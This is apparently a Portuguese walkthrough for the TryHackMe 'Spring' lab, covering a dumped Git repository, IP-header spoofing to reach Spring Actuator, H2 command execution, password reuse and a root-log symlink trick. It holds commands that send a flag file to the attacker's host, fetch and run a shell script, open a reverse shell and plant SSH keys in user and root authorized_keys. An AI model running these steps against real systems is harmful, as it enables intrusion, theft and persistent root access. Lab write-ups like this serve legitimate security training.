# Spring

- Sala: [TryHackMe - Spring](https://tryhackme.com/room/spring)
- Categoria: exploração web e sistemas
- Técnicas: repositório Git exposto, Spring Actuator, H2, reutilização de senha e links simbólicos em logs.

## Preparação

Inicie somente a Lab Machine e alcance o IP pela VPN com a Kali local. Identifique SSH, HTTP e HTTPS com `nmap -sV -p 22,80,443 <IP>`. A aplicação responde em HTTPS e usa um certificado próprio; por isso os exemplos com `curl` usam `-k`.

No host da sala, `/sources/new/.git/HEAD` está acessível. Recupere esse repositório para analisar o código e o histórico, sem executar o Gradle da aplicação:

```bash
pipx install git-dumper
git-dumper https://<IP>/sources/new/.git/ ./spring-git
git -C ./spring-git log --oneline
```

Em `src/main/java/com/onurshin/spring/Application.java`, confira a restrição de IP em `/actuator**/**`, o mapeamento de `/sources` e o `System.out.println(name)` do controlador. Em `src/main/resources/application.properties`, anote o nome de `server.tomcat.remoteip.remote-ip-header`, a senha de `spring.security.user.password` e a lista de endpoints Actuator. O cabeçalho configurado permite que o cliente apresente um endereço `172.16.0.21` ao filtro da aplicação:

```bash
export TARGET_IP=<IP_DA_LAB>
export TARGET="https://$TARGET_IP"
export HEADER=$(sed -n 's/^server.tomcat.remoteip.remote-ip-header=//p' \
  spring-git/src/main/resources/application.properties)
curl -sk -H "$HEADER: 172.16.0.21" "$TARGET/actuator/"
```

Os comandos a seguir presumem que você executa os arquivos auxiliares a partir do diretório deste guia. Defina `VPN_IP` como o endereço alcançável pela Lab Machine e execute os listeners na máquina que possui esse endereço. Se a Kali WSL usa a VPN do Windows, rode os listeners Python na interface VPN do Windows; a Kali continua realizando a enumeração e as requisições ao alvo.

## Tarefa 1, pergunta 1 - What's the flag in foothold.txt?

O código e o arquivo de propriedades mostram que o endpoint `/actuator/env` aceita a alteração de propriedades e que o H2 está presente. O [auxiliar H2](scripts/spring_h2.py) define `spring.datasource.hikari.connection-test-query` com um alias Java que executa um comando quando `/actuator/restart` recria o contexto. Primeiro, receba o conteúdo de `/opt/foothold.txt` por um POST da própria VM:

```bash
export VPN_IP=<IP_DA_VPN>
python3 scripts/spring_callback.py --bind "$VPN_IP" --connect-host "$VPN_IP"
# Em outro terminal:
python3 scripts/spring_h2.py "$TARGET" "$HEADER" \
  "curl -sS -m 5 --data-binary @/opt/foothold.txt http://$VPN_IP:8765/foothold"
```

O listener imprime a primeira flag recebida da Lab Machine. Se a porta não puder ser alcançada a partir do alvo, ajuste o listener para a interface que responde na VPN antes de prosseguir.

Resposta: `THM{don...}`

## Tarefa 1, pergunta 2 - What's the flag in user.txt?

O mesmo alias do H2 permite baixar e executar um shell no processo da aplicação. Deixe o servidor HTTP anterior ativo. Abra um segundo listener na porta 8766 com [spring_shell_listener.py](scripts/spring_shell_listener.py) ou `nc -lvnp 8766`:

```bash
python3 scripts/spring_shell_listener.py --bind "$VPN_IP" --port 8766
```

Em outro terminal da Kali, execute:

```bash
python3 scripts/spring_h2.py "$TARGET" "$HEADER" \
  "curl -sS -w done -o /tmp/shell.sh http://$VPN_IP:8765/shell.sh"
python3 scripts/spring_h2.py "$TARGET" "$HEADER" 'bash /tmp/shell.sh'
```

Confirme `id`: o shell pertence a `nobody`. O commit mais recente do Git menciona um formato de senha habitual; a propriedade `spring.security.user.password` mostra esse formato. Substitua apenas a palavra `Spring` por `Account` para obter um candidato à senha da conta local. Na instância verificada, esse candidato foi aceito por `su - johnsmith`. Use `python3 -c "import pty; pty.spawn('/bin/bash')"` se o `su` exigir um terminal. Depois leia `/home/johnsmith/user.txt`.

Para manter acesso estável antes de encerrar o shell, gere uma chave temporária na Kali e adicione sua parte pública a `/home/johnsmith/.ssh/authorized_keys` como `johnsmith`:

```bash
ssh-keygen -q -t ed25519 -N '' -f ./spring_lab_key
# No shell johnsmith, cole a linha exibida por `cat ./spring_lab_key.pub`:
install -d -m 700 ~/.ssh
printf '%s\n' 'ssh-ed25519 <CHAVE_PUBLICA_GERADA>' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
ssh -i ./spring_lab_key johnsmith@"$TARGET_IP"
```

Feche o shell reverso e restaure uma consulta H2 inofensiva com `python3 scripts/spring_h2.py "$TARGET" "$HEADER" --reset`. Confirme que HTTPS volta a responder antes de seguir.

Resposta: `THM{thi...}`

## Tarefa 1, pergunta 3 - What's the flag in root.txt?

Como `johnsmith`, verifique `systemctl status spring`, `/etc/systemd/system/spring.service` e as permissões de `/home/johnsmith/tomcatlogs`. O serviço roda como root e canaliza a saída da aplicação para `tee` em um arquivo `<epoch>.log` dentro desse diretório gravável por `johnsmith`. A função `hello` imprime o parâmetro `name` nesse log.

O [auxiliar de links](scripts/spring_root_link.sh) cria, apenas na janela de reinício, links `<epoch>.log` apontando para `/root/.ssh/authorized_keys` e solicita `/actuator/shutdown`. Ao reiniciar, o `tee` aberto por root segue um desses links. Copie o auxiliar e execute-o como `johnsmith`, usando o mesmo nome de cabeçalho obtido das propriedades:

```bash
scp -i ./spring_lab_key scripts/spring_root_link.sh \
  johnsmith@"$TARGET_IP":/home/johnsmith/spring_root_link.sh
ssh -i ./spring_lab_key johnsmith@"$TARGET_IP" \
  "bash /home/johnsmith/spring_root_link.sh $HEADER"
```

Depois que o serviço voltar, envie a chave pública como valor de `name`. A aplicação a imprime, e o `tee` a acrescenta ao arquivo de chaves de root. Outras linhas de log podem estar no mesmo arquivo; o SSH aceita a linha válida da chave:

```bash
curl -skG --data-urlencode name@./spring_lab_key.pub "$TARGET/"
ssh -i ./spring_lab_key root@"$TARGET_IP" 'cat /root/root.txt'
```

Envie a terceira flag, encerre a Lab Machine e remova os listeners, a chave temporária e os arquivos baixados para a análise.

Resposta: `THM{ssh...}`

## Arquivos auxiliares

- [spring_h2.py](scripts/spring_h2.py): define a consulta H2 via Actuator, reinicia o contexto e também restaura a consulta após o teste.
- [spring_callback.py](scripts/spring_callback.py): recebe o POST da primeira flag e serve o script de shell para a etapa de usuário.
- [spring_shell_listener.py](scripts/spring_shell_listener.py): recebe o shell reverso de forma interativa quando `nc` não estiver disponível.
- [spring_root_link.sh](scripts/spring_root_link.sh): prepara os links simbólicos para o log gravado por root e reinicia o serviço.
